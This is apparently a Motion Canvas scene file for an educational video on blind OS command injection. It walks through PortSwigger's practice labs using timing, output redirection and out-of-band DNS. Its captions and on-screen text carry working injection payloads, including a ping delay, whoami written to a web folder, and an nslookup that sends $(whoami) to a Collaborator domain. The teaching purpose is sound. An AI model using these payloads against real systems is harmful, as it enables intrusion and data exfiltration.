// Scene 03 — blind execution: timing, output redirection, out-of-band DNS,
// and the out-of-band exfiltration lab walkthrough.
import { Line, Node, Rect, Txt, makeScene2D } from "@motion-canvas/2d";
import {
  all,
  createRef,
  createSignal,
  easeInOutCubic,
  easeOutBack,
  easeOutCubic,
  type ThreadGenerator,
} from "@motion-canvas/core";
import {
  Backdrop,
  C,
  CaptionRail,
  Chip,
  MONO,
  ShellPipeline,
  ShotRunner,
  Snippet,
  Stamp,
  pacer,
  typeText,
} from "../components";

const D: Record<string, number> = { "15": 22.1, "16": 19.933333333333334, "17": 16.266666666666666, "18": 30.333333333333332, "19": 19.1, "20": 21.9, "21": 23.9, "22": 23.3 };

const CAPS: Record<string, string> = {
  "15": "Most real endpoints never echo command output. Take a feedback mailer: succeed or fail, the page returns the exact same Thank you message. That is blind OS command injection, spanning four of PortSwigger's five labs. Without echoed output, three channels confirm execution.",
  "16": "First, time delays, PortSwigger's second lab: inject ||, ping -c ten one twenty-seven dot zero dot zero dot one, ||. Ten loopback packets fire one second apart, delaying the HTTP response by nearly ten seconds.",
  "17": "Second, output redirection, the third lab: use > to write whoami into a web-served folder like slash var slash w w w slash images, then read that file back through the site's image endpoint.",
  "18": "What if commands run asynchronously on a background worker so response timing stays flat, and no public folder is writable? Use out-of-band detection, or O.A.S.T., as in PortSwigger's Blind OS command injection with out-of-band interaction lab. Firewalls routinely block outbound web requests on ports eighty and four four three, yet servers still resolve hostnames through internal DNS resolvers.",
  "19": "Burp Collaborator acts as the authoritative DNS nameserver for a unique domain it assigns you. Run nslookup against that domain, and recursive DNS forwards the lookup straight to your Collaborator log, carrying any prepended subdomain secret along with it.",
  "20": "Let's walk through PortSwigger's fifth lab, Blind OS command injection with out-of-band data exfiltration. Submit the feedback form and send POST slash feedback slash submit to Burp Repeater. Every test returns an empty status two hundred, with zero echoed output.",
  "21": "Step one, grab a unique domain from Burp Collaborator and replace email with x, ||, nslookup, plus, your Collaborator domain, ||. Click Poll now: a DNS lookup lands in Collaborator, proving blind execution. Step two, exfiltrate data over that same channel.",
  "22": "Prepend $( ) whoami dot, or backtick whoami backtick dot, right before your Collaborator domain and send it again. Poll Collaborator: the server now resolves peter dash eight x four q dot your Collaborator domain. Copy that username into Submit solution, and the lab is solved.",
};

export default makeScene2D(function* (view) {
  const clock = createSignal(0);
  const cap = new CaptionRail();
  const stage = createRef<Node>();

  view.add(
    <>
      <Backdrop tag="Blind channels" index="03" series="OS COMMAND INJECTION EXPLAINED" />
      <Node ref={stage} />
      {cap}
    </>,
  );

  const shots = new ShotRunner(cap, clock, D, CAPS);
  const shot = (id: string, body: ThreadGenerator, world?: Node) => shots.run(id, body, world);
  const resetCamera = () => {
    stage().position([0, 0]);
    stage().scale(1);
    stage().rotation(0);
  };

  // ===================== shot 7: blind — timing + redirection =============
  const w7 = createRef<Node>();
  const pipe7 = createRef<ShellPipeline>();
  const timer7 = createRef<Node>();
  const bar7 = createRef<Rect>();
  const barTxt7 = createRef<Txt>();
  const redir7 = createRef<Node>();
  const fetch7 = createRef<Node>();

  stage().add(
    <Node ref={w7} opacity={0}>
      <ShellPipeline ref={pipe7} y={-318} />
      <Node ref={timer7} x={-450} y={-60} opacity={0}>
        <Rect width={800} height={250} fill={C.panel} stroke={C.amber} lineWidth={2.5}>
          <Txt text="LAB 2 · TIME DELAY" fill={C.amber} fontFamily={MONO} fontSize={17} letterSpacing={2} x={-370} offsetX={-1} y={-96} />
          <Txt text="email=x||ping -c 10 127.0.0.1||" fill={C.ink} fontFamily={MONO} fontSize={18} x={-370} offsetX={-1} y={-56} />
          <Rect ref={bar7} width={40} height={26} x={-370} y={14} fill={C.coral} />
          <Txt ref={barTxt7} text="0.06 s" x={-370} offsetX={-1} y={62} fill={C.muted} fontFamily={MONO} fontSize={20} />
          <Txt text="ten packets, one second apart" fill={C.dim} fontFamily={MONO} fontSize={16} x={30} y={14} />
        </Rect>
      </Node>
      <Node ref={redir7} x={450} y={-60} opacity={0}>
        <Rect width={800} height={250} fill={C.panel} stroke={C.coral} lineWidth={2.5}>
          <Txt text="LAB 3 · OUTPUT REDIRECTION" fill={C.coral} fontFamily={MONO} fontSize={17} letterSpacing={2} x={-370} offsetX={-1} y={-96} />
          <Txt text="email=x||whoami>/var/www/images/out.txt||" fill={C.ink} fontFamily={MONO} fontSize={17} x={-370} offsetX={-1} y={-56} />
          <Txt text="GET /image?filename=out.txt" fill={C.mintSoft} fontFamily={MONO} fontSize={18} x={-370} offsetX={-1} y={-6} />
          <Txt text="→  peter-wiener" fill={C.coral} fontFamily={MONO} fontSize={22} fontWeight={800} x={-370} offsetX={-1} y={44} />
          <Txt text="the site serves its own folder" fill={C.dim} fontFamily={MONO} fontSize={16} x={-370} offsetX={-1} y={92} />
        </Rect>
      </Node>
      <Node ref={fetch7} y={236} opacity={0}>
        <Chip text="no echo on the page  ·  prove execution through the clock or the disk" color={C.shell} size={20} />
      </Node>
    </Node>,
  );


  // ===================== shot 8: OOB DNS ==================================
  const w8 = createRef<Node>();
  const wall8 = createRef<Node>();
  const dns8 = createRef<Line>();
  const collab8 = createRef<Node>();
  const log8 = createRef<Txt>();
  const http8 = createRef<Node>();

  stage().add(
    <Node ref={w8} opacity={0}>
      <Node ref={http8} x={-520} y={-190} opacity={0}>
        <Snippet
          w={520}
          h={110}
          title="TARGET SERVER"
          accent={C.obj}
          lines={[{ t: "os.system(cmd)", c: C.mintSoft }]}
        />
      </Node>
      <Line
        ref={dns8}
        points={[[-230, -190], [-40, -190], [80, -40], [300, -40]]}
        stroke={C.coral}
        lineWidth={3}
        endArrow
        arrowSize={14}
        end={0}
      />
      <Node ref={wall8} x={-10} y={-260} opacity={0}>
        <Rect width={150} height={190} fill={C.canvas} stroke={C.coral} lineWidth={3}>
          <Txt text="FIREWALL" fill={C.coral} fontFamily={MONO} fontSize={15} letterSpacing={2} y={-56} />
          <Txt text="80 / 443" fill={C.muted} fontFamily={MONO} fontSize={16} y={-18} />
          <Txt text="BLOCKED" fill={C.coral} fontFamily={MONO} fontSize={15} y={18} />
          <Txt text="53 open" fill={C.mint} fontFamily={MONO} fontSize={15} y={54} />
        </Rect>
      </Node>
      <Node ref={collab8} x={300} y={60} opacity={0}>
        <Rect width={620} height={190} fill={C.panel} stroke={C.amber} lineWidth={2.5}>
          <Txt text="BURP COLLABORATOR · AUTHORITATIVE DNS" fill={C.amber} fontFamily={MONO} fontSize={16} letterSpacing={1} y={-70} />
          <Txt
            ref={log8}
            text=""
            x={-290}
            offsetX={-1}
            y={-6}
            width={580}
            textAlign="left"
            fill={C.mintSoft}
            fontFamily={MONO}
            fontSize={18}
          />
        </Rect>
      </Node>
      <Node y={-40} x={-520}>
        <Txt text="DNS 53  →  recursive resolver  →  *.oastify.com" fill={C.muted} fontFamily={MONO} fontSize={18} />
      </Node>
    </Node>,
  );


  // ===================== shot 9: the exfiltration walkthrough ============
  const w9 = createRef<Node>();
  const req9 = [createRef<Node>(), createRef<Node>(), createRef<Node>()];
  const log9 = [createRef<Node>(), createRef<Node>(), createRef<Node>()];
  const solved9 = createRef<Node>();

  stage().add(
    <Node ref={w9} opacity={0}>
      {[
        "POST /feedback/submit   name=x & email=x",
        "email=x||nslookup k9m2.oastify.com||",
        "email=x||nslookup $(whoami).k9m2.oastify.com||",
      ].map((t, i) => (
        <Node ref={req9[i]} x={-420} y={-186 + i * 112} opacity={0}>
          <Snippet w={900} h={96} accent={i === 2 ? C.coral : C.rule} lines={[{ t, c: i === 2 ? C.coral : C.mintSoft }]} />
        </Node>
      ))}
      {[
        ["200 {} — no output", C.muted],
        ["DNS A query logged", C.mint],
        ["peter-8x4q.your-domain", C.coral],
      ].map(([t, color], i) => (
        <Node ref={log9[i]} x={520} y={-186 + i * 112} opacity={0}>
          <Rect width={620} height={96} fill={C.panel} stroke={color as string} lineWidth={2}>
            <Txt text={t as string} fill={color as string} fontFamily={MONO} fontSize={20} fontWeight={700} />
          </Rect>
        </Node>
      ))}
      <Node ref={solved9} y={236} opacity={0}>
        <Stamp text="LAB SOLVED" color={C.mint} size={28} rotate={-6} />
      </Node>
    </Node>,
  );

  yield* shot(
    "15",
    (function* (): ThreadGenerator {
      const p = pacer(clock, D["15"]);
      const pipe = pipe7();
      resetCamera();
      yield* w7().opacity(1,0.45,easeOutCubic);
      yield* p.at(0.05);
      yield* pipe.build(0.3);
      yield* p.at(0.56);
      yield* pipe.highlight(4, C.coral, 0.4);
      yield* p.at(0.82);
      yield* fetch7().opacity(1,0.4,easeOutCubic);
      yield* p.end();
    })(),
    w7(),
  );
  yield* shot(
    "16",
    (function* (): ThreadGenerator {
      const p = pacer(clock, D["16"]);
      resetCamera();
      yield* p.at(0.06);
      yield* timer7().opacity(1,0.42,easeOutCubic);
      yield* p.at(0.32);
      yield* all(bar7().width(560,1.6,easeOutCubic), barTxt7().text("9.1 s",0), barTxt7().fill(C.coral,0.2));
      yield* p.end();
    })(),
    w7(),
  );
  yield* shot(
    "17",
    (function* (): ThreadGenerator {
      const p = pacer(clock, D["17"]);
      resetCamera();
      yield* p.at(0.06);
      yield* redir7().opacity(1,0.42,easeOutCubic);
      yield* p.at(0.46);
      yield* redir7().scale(1.02,0.4,easeOutCubic).to(1,0.3);
      yield* p.at(0.66);
      yield* fetch7().opacity(1,0.4,easeOutCubic);
      yield* p.at(0.8);
      yield* all(stage().position([120,20],0.7,easeInOutCubic), stage().scale(1.14,0.7,easeInOutCubic));
      yield* p.end();
    })(),
    w7(),
  );
  yield* shot(
    "18",
    (function* (): ThreadGenerator {
      const p = pacer(clock, D["18"]);
      resetCamera();
      yield* w8().opacity(1,0.45,easeOutCubic);
      yield* p.at(0.06);
      yield* http8().opacity(1,0.4,easeOutCubic);
      yield* p.at(0.36);
      yield* wall8().opacity(1,0.42,easeOutCubic);
      yield* p.at(0.72);
      yield* stage().scale(1.06,0.5,easeInOutCubic);
      yield* p.end();
    })(),
    w8(),
  );
  yield* shot(
    "19",
    (function* (): ThreadGenerator {
      const p = pacer(clock, D["19"]);
      resetCamera();
      yield* p.at(0.06);
      yield* dns8().end(1,0.9,easeInOutCubic);
      yield* p.at(0.44);
      yield* collab8().opacity(1,0.42,easeOutCubic);
      yield* p.at(0.62);
      log8().text("");
      yield* typeText(log8(), "Query:  k9m2.oastify.com", 34);
      yield* p.end();
    })(),
    w8(),
  );
  yield* shot(
    "20",
    (function* (): ThreadGenerator {
      const p = pacer(clock, D["20"]);
      resetCamera();
      yield* w9().opacity(1,0.45,easeOutCubic);
      yield* p.at(0.06);
      yield* all(req9[0]().opacity(1,0.32,easeOutCubic), req9[0]().position.x(-420,0.36,easeOutBack));
      yield* p.at(0.44);
      yield* all(log9[0]().opacity(1,0.32,easeOutCubic), log9[0]().position.x(520,0.36,easeOutBack));
      yield* p.at(0.74);
      yield* all(req9[1]().opacity(1,0.32,easeOutCubic), req9[1]().position.x(-420,0.36,easeOutBack));
      yield* p.end();
    })(),
    w9(),
  );
  yield* shot(
    "21",
    (function* (): ThreadGenerator {
      const p = pacer(clock, D["21"]);
      resetCamera();
      yield* p.at(0.08);
      yield* all(log9[1]().opacity(1,0.32,easeOutCubic), log9[1]().position.x(520,0.36,easeOutBack));
      yield* p.at(0.42);
      yield* all(req9[2]().opacity(1,0.32,easeOutCubic), req9[2]().position.x(-420,0.36,easeOutBack));
      yield* p.at(0.72);
      yield* all(log9[2]().opacity(1,0.32,easeOutCubic), log9[2]().position.x(520,0.36,easeOutBack));
      yield* p.end();
    })(),
    w9(),
  );
  yield* shot(
    "22",
    (function* (): ThreadGenerator {
      const p = pacer(clock, D["22"]);
      resetCamera();
      yield* p.at(0.1);
      yield* solved9().opacity(1,0.3,easeOutBack);
      yield* p.at(0.3);
      yield* all(solved9().scale(1.12,0.25,easeOutBack), stage().position([-120,20],0.7,easeInOutCubic), stage().scale(1.18,0.7,easeInOutCubic));
      yield* p.at(0.52);
      yield* solved9().scale(1,0.2,easeOutCubic);
      yield* p.end();
    })(),
    w9(),
  );
});
